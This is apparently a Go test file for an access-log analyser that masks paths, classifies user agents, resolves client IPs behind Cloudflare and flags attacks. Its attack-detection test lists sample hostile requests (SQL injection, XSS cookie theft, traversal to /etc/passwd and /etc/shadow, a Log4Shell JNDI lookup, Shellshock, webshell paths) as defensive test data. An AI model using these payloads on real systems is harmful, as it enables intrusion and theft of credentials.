package accesslog

import (
	"fmt"
	"strings"
	"testing"
	"time"
)

func TestMaskPath(t *testing.T) {
	for in, want := range map[string]string{
		"/":                                  "/",
		"":                                   "/",
		"/blog/how-to-secure-a-linux-server": "/blog/how-to-secure-a-linux-server",
		"/order/1234567":                     "/order/{id}",
		"/order/12345":                       "/order/12345",
		"/u/0b5d3c8e-9f1a-4c2b-8d7e-6a5b4c3d2e1f/x":     "/u/{id}/x",
		"/reset/a3f9c0d1e2b4a6c8d0e2f4a6":               "/reset/{token}",
		"/dl/Zm9vYmFyYmF6cXV4MTIzNDU2Nzg5MA.pdf":        "/dl/{token}.pdf",
		"/reset/k3j2v9x0q8w7m4n1b6z5t2r8":               "/reset/{token}",
		"/reset/MFZWIZLTOQ2GC3LQNRSXG5A7":               "/reset/{token}",
		"/dl/k3j2v9x0q8w7m4n1b6z5t2r8.zip":              "/dl/{token}.zip",
		"/reset/k3j2v9x0q8w7m4n1b6z":                    "/reset/k3j2v9x0q8w7m4n1b6z",
		"/reset/k3j2v9x0q8w7m4n1b6z5":                   "/reset/{token}",
		"/blog/how-to-secure-a-linux-server-2026":       "/blog/how-to-secure-a-linux-server-2026",
		"/p/iphone15promax128gb":                        "/p/iphone15promax128gb",
		"/p/iphone-15-pro-max-128gb-case":               "/p/iphone-15-pro-max-128gb-case",
		"/tag/donaudampfschifffahrt2026":                "/tag/donaudampfschifffahrt2026",
		"/unsubscribe/jane.doe@example.org":             "/unsubscribe/{email}",
		"/wp-content/uploads/2026/12/photo.jpg":         "/wp-content/uploads/2026/12/photo.jpg",
		"/wp-content/themes/twentytwentyfive/style.css": "/wp-content/themes/twentytwentyfive/style.css",
	} {
		if got := MaskPath(in); got != want {
			t.Errorf("MaskPath(%q) = %q, want %q", in, got, want)
		}
	}
	long := MaskPath("/" + strings.Repeat("\u00e9", 300))
	if len(long) > MaxPathLen || !strings.HasSuffix(long, "…") {
		t.Fatalf("long path not cut: %d bytes", len(long))
	}
}

func TestSplitTarget(t *testing.T) {
	for in, want := range map[string]struct {
		p string
		q bool
	}{
		"/a?b=1":                    {"/a", true},
		"/a":                        {"/a", false},
		"http://evil.example/x?y=1": {"/x", true},
		"https://evil.example":      {"/", false},
		"/a#frag":                   {"/a", false},
	} {
		p, q := SplitTarget(in)
		if p != want.p || q != want.q {
			t.Errorf("SplitTarget(%q) = %q %v", in, p, q)
		}
	}
}

func TestClassifyUA(t *testing.T) {
	for ua, want := range map[string][2]string{
		"":  {UAEmpty, "empty"},
		"-": {UAEmpty, "empty"},
		"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36":           {UABrowser, "Chrome"},
		"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36 Edg/131.0": {UABrowser, "Edge"},
		"Mozilla/5.0 (iPhone; CPU iPhone OS 18_0 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/18.0 Safari/604.1": {UABrowser, "Safari"},
		"Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)":                                                  {UASearch, "Googlebot"},
		"Mozilla/5.0 AppleWebKit/537.36 (KHTML, like Gecko; compatible; GPTBot/1.2; +https://openai.com/gptbot)":                    {UAAI, "GPTBot"},
		"Mozilla/5.0 (compatible; ClaudeBot/1.0; +claudebot@anthropic.com)":                                                         {UAAI, "ClaudeBot"},
		"Mozilla/5.0 (compatible; AhrefsBot/7.0; +http://ahrefs.com/robot/)":                                                        {UASEO, "AhrefsBot"},
		"sqlmap/1.8.2#stable (https://sqlmap.org)":                                                                                  {UAScanner, "sqlmap"},
		"Mozilla/5.0 (Windows NT 10.0; Win64; x64) Nuclei - Open-source project (github.com/projectdiscovery/nuclei)":               {UAScanner, "Nuclei"},
		"WPScan v3.8.25 (https://wpscan.com/wordpress-security-scanner)":                                                            {UAScanner, "WPScan"},
		"curl/8.5.0":             {UAScript, "curl"},
		"python-requests/2.32.3": {UAScript, "python-requests"},
		"Mozilla/5.0 (compatible; CensysInspect/1.1; +https://about.censys.io/)": {UAResearch, "Censys"},
		"SomethingCrawler/1.0":               {UABot, "other"},
		"Mozilla/5.0 (X11; Linux) Foo":       {UABrowser, "other"},
		"Lynx/2.9":                           {UAOther, "other"},
		"WordPress/6.7; https://example.org": {UAMonitor, "WordPress"},
	} {
		c, f := ClassifyUA(ua)
		if c != want[0] || f != want[1] {
			t.Errorf("ClassifyUA(%q) = %s/%s, want %s/%s", ua, c, f, want[0], want[1])
		}
	}
}

func TestRefererHost(t *testing.T) {
	for _, c := range []struct{ ref, site, want string }{
		{"https://www.google.com/search?q=secret", "example.org", "www.google.com"},
		{"https://example.org/page", "example.org", ""},
		{"https://www.example.org/page", "example.org", ""},
		{"-", "example.org", ""},
		{"android-app://com.google.android.gm/", "example.org", ""},
		{"not a url", "example.org", ""},
	} {
		if got := RefererHost(c.ref, c.site); got != c.want {
			t.Errorf("RefererHost(%q) = %q", c.ref, got)
		}
	}
}

func TestDetectAttacks(t *testing.T) {
	hits := map[string]string{ // target → category
		"/product.php?id=1%20UNION%20ALL%20SELECT%20NULL,concat(user(),0x3a,version())--": AttackSQLi,
		"/item?id=1'%20OR%20'1'='1":                                              AttackSQLi,
		"/search?q=1%27%20AND%20SLEEP(5)--%20-":                                  AttackSQLi,
		"/?id=1%2527%2520or%25201%253D1":                                         AttackSQLi, // double encoded
		"/x?a=1;DROP TABLE users":                                                AttackSQLi,
		"/?id=extractvalue(1,concat(0x7e,version()))":                            AttackSQLi,
		"/search?q=%3Cscript%3Ealert(1)%3C/script%3E":                            AttackXSS,
		"/?q=%22%3E%3Cimg%20src=x%20onerror=alert(1)%3E":                         AttackXSS,
		"/?next=javascript:alert(document.cookie)":                               AttackXSS,
		"/download?file=../../../../etc/passwd":                                  AttackTraversal,
		"/static/..%2f..%2f..%2fwindows/win.ini":                                 AttackTraversal,
		"/index.php?page=php://filter/convert.base64-encode/resource=index":      AttackInclusion,
		"/?x=${jndi:ldap://203.0.113.5/a}":                                       AttackRCE,
		"/cgi-bin/ping?host=127.0.0.1;cat%20/etc/shadow":                         AttackRCE,
		"/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php":                    AttackRCE,
		"/index.php?-d+allow_url_include%3d1+-d+auto_prepend_file%3dphp://input": AttackRCE,
		"/.env":                               AttackProbe,
		"/.git/config":                        AttackProbe,
		"/wp-config.php.bak":                  AttackProbe,
		"/wp-config.php~":                     AttackProbe,
		"/backup.sql":                         AttackProbe,
		"/phpmyadmin/index.php":               AttackProbe,
		"/server-status":                      AttackProbe,
		"/boaform/admin/formLogin":            AttackProbe,
		"/wp-content/plugins/hello/xleet.php": AttackWebshell,
		"/alfa.php":                           AttackWebshell,
		"/wso.php":                            AttackWebshell,
	}
	var m []Match
	for target, want := range hits {
		m = DetectAttacks(target, "Mozilla/5.0", UABrowser, "Chrome", m)
		found := false
		for _, x := range m {
			if x.Category == want {
				found = true
			}
		}
		if !found {
			t.Errorf("%q: want %s, got %+v", target, want, m)
		}
	}

	clean := []string{
		"/", "/blog/select-the-best-plan", "/products?sort=price&order=desc", "/search?q=union+station+tickets",
		"/wp-content/themes/twentytwentyfive/style.css?ver=6.7", "/wp-admin/admin-ajax.php?action=heartbeat",
		"/api/v1/items?filter=name%3D%27abc%27", "/about.php", "/wp-content/plugins/woo/setup.php",
		"/wp-content/plugins/akismet/akismet.php", "/feed/?paged=2", "/?s=o%27reilly", "/page/2/",
		"/login?redirect=https%3A%2F%2Fexample.org%2Faccount", "/contact-us", "/assets/app.min.js?v=123",
		"/images/logo.svg", "/sitemap.xml", "/robots.txt", "/.well-known/acme-challenge/abc", "/status",
		"/shop/admin-tools-guide", "/docs/console-commands", "/blog/debugging-tips", "/index.php?route=product/category&path=20",
	}
	for _, target := range clean {
		if m = DetectAttacks(target, "Mozilla/5.0", UABrowser, "Chrome", m); len(m) > 0 {
			t.Errorf("false positive %q: %+v", target, m)
		}
	}

	// payload in the User-Agent and a known attack tool
	m = DetectAttacks("/", "() { :; }; /bin/bash -c 'id'", UAOther, "other", m)
	if len(m) != 1 || m[0].Category != AttackRCE || m[0].Rule != "rce-shellshock-ua" {
		t.Errorf("shellshock: %+v", m)
	}
	m = DetectAttacks("/", "sqlmap/1.8", UAScanner, "sqlmap", m)
	if len(m) != 1 || m[0].Category != AttackScanner {
		t.Errorf("scanner: %+v", m)
	}
}

func TestLoginAttempt(t *testing.T) {
	if !IsLoginAttempt("POST", "/wp-login.php") || !IsLoginAttempt("POST", "/blog/xmlrpc.php") {
		t.Fatal("login POST not counted")
	}
	if IsLoginAttempt("GET", "/wp-login.php") {
		t.Fatal("GET counted as a login attempt")
	}
}

func TestResolveCloudflare(t *testing.T) {
	p := NewProxies(nil, []string{"10.0.0.0/8"})
	cases := []struct {
		e    Entry
		want string
		cf   bool
		miss bool
	}{
		{Entry{Peer: "198.51.100.1"}, "198.51.100.1", false, false},
		{Entry{Peer: "198.51.100.1", CFIP: "192.0.2.1"}, "198.51.100.1", false, false}, // forged header from a non-edge
		{Entry{Peer: "172.70.1.1", CFIP: "192.0.2.1"}, "192.0.2.1", true, false},
		{Entry{Peer: "2606:4700::1", CFIP: "2001:db8::9"}, "2001:db8::9", true, false},
		{Entry{Peer: "172.70.1.1"}, "", true, true},                             // behind CF, real IP not logged
		{Entry{Peer: "172.70.1.1", XFF: "192.0.2.7"}, "192.0.2.7", true, false}, // XFF fallback
		{Entry{Peer: "172.70.1.1", XFF: "198.51.100.77, 192.0.2.7"}, "192.0.2.7", true, false},
		// The visitor's own address belongs to Cloudflare (a Worker): what it wrote before that names somebody else.
		{Entry{Peer: "172.70.1.1", XFF: "198.51.100.77, 2a06:98c0:3600::103"}, "", true, true},
		{Entry{Peer: "172.70.1.1", XFF: "198.51.100.77, 10.1.1.1"}, "", true, true},
		{Entry{Peer: "10.1.1.1", XFF: "192.0.2.8, 172.70.1.1"}, "192.0.2.8", false, false}, // edge, then our proxy
		{Entry{Peer: "10.1.1.1", XFF: "192.0.2.8, 172.70.1.1, 10.1.1.2"}, "192.0.2.8", false, false},
		{Entry{Peer: "10.1.1.1", XFF: "198.51.100.77, 2a06:98c0:3600::103, 172.70.1.1"}, "", false, true},
		{Entry{Peer: "10.1.1.1", XFF: "198.51.100.77, 10.9.9.9, 172.70.1.1"}, "", false, true},
		{Entry{Peer: "10.1.1.1", XFF: "-"}, "", false, true},
		{Entry{Peer: "10.1.1.1", XFF: "203.0.113.50, 192.0.2.8"}, "192.0.2.8", false, false}, // right-most untrusted
		{Entry{Peer: "::ffff:198.51.100.3"}, "198.51.100.3", false, false},
	}
	for _, c := range cases {
		got := p.Resolve(&c.e)
		addr := ""
		if got.Addr.IsValid() {
			addr = got.Addr.String()
		}
		if addr != c.want || got.Cloudflare != c.cf || got.Unresolved != c.miss {
			t.Errorf("%+v → %+v", c.e, got)
		}
	}
}

// $proxy_add_x_forwarded_for ends with the connecting address, $http_x_forwarded_for does not.
func TestForwardedVariables(t *testing.T) {
	for _, c := range []struct{ variable, logged, want string }{
		{"http_x_forwarded_for", "198.51.100.77, 192.0.2.7", "192.0.2.7"},
		{"proxy_add_x_forwarded_for", "198.51.100.77, 192.0.2.7, 172.70.1.1", "192.0.2.7"},
		{"proxy_add_x_forwarded_for", "198.51.100.77, 2a06:98c0:3600::103, 172.70.1.1", ""},
		{"proxy_add_x_forwarded_for", "172.70.1.1", ""}, // no header
	} {
		f, err := NginxFormat("x", `$remote_addr [$time_local] "$request" $status "$`+c.variable+`"`)
		if err != nil || !f.HasRealIPHeader() {
			t.Fatal(err)
		}
		var e Entry
		if err := NewParser(f).Parse([]byte(`172.70.1.1 [24/Dec/2026:10:00:00 +0000] "GET / HTTP/1.1" 200 "`+c.logged+`"`), &e); err != nil {
			t.Fatal(err)
		}
		got := NewProxies(nil, nil).Resolve(&e)
		if (c.want == "") != got.Unresolved || (c.want != "" && got.Addr.String() != c.want) {
			t.Errorf("%s %q → %+v, want %q", c.variable, c.logged, got, c.want)
		}
	}
}

func TestTopK(t *testing.T) {
	k := NewTopK[struct{}](16)
	// 5 heavy keys among 2000 one-off keys
	for i := range 2000 {
		k.Add(fmt.Sprintf("noise-%d", i), 1)
		if i%10 == 0 {
			for h := range 5 {
				k.Add(fmt.Sprintf("heavy-%d", h), int64(h+1))
			}
		}
	}
	top := k.Top(5)
	for i, it := range top {
		if want := fmt.Sprintf("heavy-%d", 4-i); it.Key != want {
			t.Fatalf("rank %d = %s (%d), want %s", i, it.Key, it.Count, want)
		}
	}
	if k.Len() != 16 {
		t.Fatalf("tracked %d keys", k.Len())
	}
}

func TestHLL(t *testing.T) {
	for _, n := range []int{1, 50, 1000, 20000} {
		var h HLL
		for i := range n {
			h.Add(fmt.Sprintf("198.51.%d.%d", i/256, i%256))
			h.Add(fmt.Sprintf("198.51.%d.%d", i/256, i%256)) // duplicates do not count
		}
		got := h.Estimate()
		if d := float64(got-int64(n)) / float64(n); d > 0.1 || d < -0.1 {
			t.Errorf("n=%d estimate=%d", n, got)
		}
	}
}

func TestAggregator(t *testing.T) {
	a := NewAggregator(nil)
	base := time.Date(2026, 12, 15, 10, 0, 0, 0, time.UTC)
	add := func(sec int, peer, cf, method, target string, status int, bytes int64, ref, ua string) {
		e := Entry{Time: base.Add(time.Duration(sec) * time.Second), Peer: peer, CFIP: cf, Method: method, Target: target,
			Proto: "HTTP/1.1", Status: status, Bytes: bytes, Referer: ref, UserAgent: ua}
		a.Add("example.org", &e)
	}
	chrome := "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0 Safari/537.36"
	for i := range 30 {
		add(i, "198.51.100.1", "", "GET", fmt.Sprintf("/page?i=%d", i), 200, 1000, "https://www.google.com/q", chrome)
	}
	for i := range 25 {
		add(60+i, "203.0.113.66", "", "POST", "/wp-login.php", 200, 10, "-", "python-requests/2.31")
	}
	add(70, "203.0.113.77", "", "GET", "/.env", 404, 5, "-", chrome)
	add(71, "203.0.113.77", "", "GET", "/?id=1%27%20or%20%271%27=%271", 500, 5, "-", chrome)
	add(72, "203.0.113.78", "", "GET", "/missing", 404, 5, "-", "")
	a.Skip("example.org", 2, 1, 0)

	tr := a.Flush(300)
	if tr == nil || len(tr.Sites) != 1 {
		t.Fatalf("flush: %+v", tr)
	}
	s := tr.Sites[0]
	if s.Requests != 58 || s.Bytes != 30000+250+15 || s.WithQuery != 31 {
		t.Fatalf("totals %d %d %d", s.Requests, s.Bytes, s.WithQuery)
	}
	if s.Proxy != "none" || s.RealIP != "direct" || s.UniqueSources < 3 || s.UniqueSources > 4 { // 4, an estimate
		t.Fatalf("proxy %s/%s unique %d", s.Proxy, s.RealIP, s.UniqueSources)
	}
	if len(s.Minutes) != 2 || s.Minutes[0].Requests != 30 || s.Minutes[1].Status["404"] != 2 || s.Minutes[1].Status["500"] != 1 {
		t.Fatalf("minutes %+v", s.Minutes)
	}
	if s.TopSources[0].Address != "198.51.100.1" || s.TopSources[0].Requests != 30 {
		t.Fatalf("top source %+v", s.TopSources[0])
	}
	if s.TopPaths[0].Path != "/page" || s.TopPaths[0].Requests != 30 {
		t.Fatalf("top path %+v", s.TopPaths[0])
	}
	if len(s.NotFoundPaths) != 2 || len(s.ErrorPaths) != 1 {
		t.Fatalf("404 %+v 5xx %+v", s.NotFoundPaths, s.ErrorPaths)
	}
	if len(s.Referers) != 1 || s.Referers[0].Host != "www.google.com" {
		t.Fatalf("referers %+v", s.Referers)
	}
	if s.Methods["POST"] != 25 || s.Methods["GET"] != 33 {
		t.Fatalf("methods %+v", s.Methods)
	}
	cats := map[string]int64{}
	for _, x := range s.Attacks {
		cats[x.Category] += x.Requests
	}
	if cats[AttackBruteForce] != 25 || cats[AttackProbe] != 1 || cats[AttackSQLi] != 1 {
		t.Fatalf("attacks %+v", s.Attacks)
	}
	if len(s.Attackers) != 2 || s.Attackers[0].Address != "203.0.113.66" || s.Attackers[0].LoginAttempts != 25 {
		t.Fatalf("attackers %+v", s.Attackers)
	}
	if got := strings.Join(s.Attackers[1].Categories, ","); got != "probe,sqli" {
		t.Fatalf("attacker categories %s", got)
	}
	if s.LinesMalformed != 2 || s.LinesOversized != 1 {
		t.Fatalf("skipped %d %d", s.LinesMalformed, s.LinesOversized)
	}
	if a.Flush(300) != nil {
		t.Fatal("second flush not empty")
	}
}

func TestAggregatorCloudflare(t *testing.T) {
	a := NewAggregator(nil)
	now := time.Date(2026, 12, 15, 10, 0, 0, 0, time.UTC)
	for i := range 10 {
		e := Entry{Time: now, Peer: "172.70.1.1", Method: "GET", Target: "/", Status: 200}
		if i < 3 {
			e.CFIP = "192.0.2.10"
		}
		a.Add("cf.example", &e)
	}
	s := a.Flush(60).Sites[0]
	if s.Proxy != "cloudflare" || s.RealIP != "missing" || s.UnresolvedRequests != 7 {
		t.Fatalf("%s/%s unresolved %d", s.Proxy, s.RealIP, s.UnresolvedRequests)
	}
	if len(s.TopSources) != 1 || s.TopSources[0].Address != "192.0.2.10" {
		t.Fatalf("an edge address was reported as a visitor: %+v", s.TopSources)
	}
}
